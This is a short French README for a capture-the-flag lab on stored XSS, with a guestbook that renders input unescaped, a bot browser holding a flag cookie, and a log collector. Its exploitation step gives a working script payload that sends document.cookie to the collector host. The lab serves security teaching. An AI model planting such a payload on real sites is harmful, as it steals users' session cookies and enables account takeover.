# CTF 06 : Vol de secret par faille XSS stockée

## Architecture
- `xss-web` (port 5000) : livre d'or vulnérable (rendu Jinja2 avec filtre `| safe`).
- `xss-bot` (interne) : navigateur Chromium automatisé visitant le livre d'or toutes les 15 secondes avec le cookie `flag`.
- `xss-collector` (port 9000) : serveur de collecte journalisant les requêtes reçues sur `/log`.

## Lancement

    docker-compose up -d --build

## Exploitation
Publier le payload suivant dans le livre d'or (`http://localhost:5000`) :

    <script>new Image().src="http://xss-collector:9000/?c="+encodeURIComponent(document.cookie);</script>

Patienter 15 secondes puis consulter `http://localhost:9000/log` pour récupérer le flag.
